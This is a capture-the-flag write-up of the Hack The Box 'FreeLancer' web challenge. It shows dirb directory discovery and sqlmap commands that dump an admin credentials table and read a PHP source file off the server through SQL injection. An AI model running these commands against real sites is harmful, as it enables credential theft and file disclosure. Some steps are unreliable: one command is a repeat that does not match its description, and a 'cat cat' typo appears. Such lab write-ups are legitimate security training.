---
title: "FreeLancer"
description: "Notes from the Hack The Box FreeLancer challenge, including discovery findings and the steps taken through the exercise."
section: lab
date: "2020-09-22T10:00:00+03:00"
permalink: "/en/posts/freelancer/"
image:
  path: /assets/img/freelancer/dirb.webp
  alt: "The dirb results for the site"
lab:
  platform: Hack The Box
  kind: challenge
  topic: Web
  tools: [dirb, sqlmap]
---

### Dictionary attack

Run `dirb` to gather as much information as possible about the target. Its output reveals this URL:

`http://docker.hackthebox.eu:31317/administrat/`

![The dirb results for the site](/assets/img/freelancer/dirb.webp)

### SQL injection

Next, run `sqlmap`.

1. Start with a crawl.

```shell
sqlmap -u  http://docker.hackthebox.eu:31625/ --crawl=2
```

This reveals the URL `http://docker.hackthebox.eu:31625/portfolio.php?id=1`.

![sqlmap going through the links of the site](/assets/img/freelancer/sqlmap-crawl.webp)

2. Run sqlmap again to find the databases.

```shell
sqlmap -u  http://docker.hackthebox.eu:31625/ --crawl=2
```

![The tables of the freelancer database](/assets/img/freelancer/sqlmap-tables.webp)

Having found the `safeadmin` table in the `freelancer` database, check it for possible users.

```shell
sqlmap -u http://docker.hackthebox.eu:31625/portfolio.php?id=1/ -T safeadmin --dump
```

As the following screenshot shows, we obtained a username and a hashed password.

![The contents of the safeadmin table](/assets/img/freelancer/table.webp)

> So far, we have used `sqlmap` to find a username and password to try at the URL discovered with `dirb`.

## Things get a little harder

After several attempts, the solution was to run `dirb` again against the `administrat` directory. This revealed `panel.php`.

```shell
dirb "http://docker.hackthebox.eu:31762/administrat/" -X.php
```

![The dirb results for php files](/assets/img/freelancer/dirb-php.webp)

Knowing that the default web directory is `/var/www/html`, we use sqlmap again to download `panel.php`.

```shell
sqlmap -u http://docker.hackthebox.eu:31762/portfolio.php?id=1 --file-read=/var/www/html/administrat/panel.php
```

![The sqlmap output for the panel.php file](/assets/img/freelancer/sqlmap-file.webp)

```shell
cat cat '/home/kali/.local/share/sqlmap/output/docker.hackthebox.eu'
```

![The source of panel.php, with the flag covered](/assets/img/freelancer/panel.webp)

Looking inside the file gives us the flag.
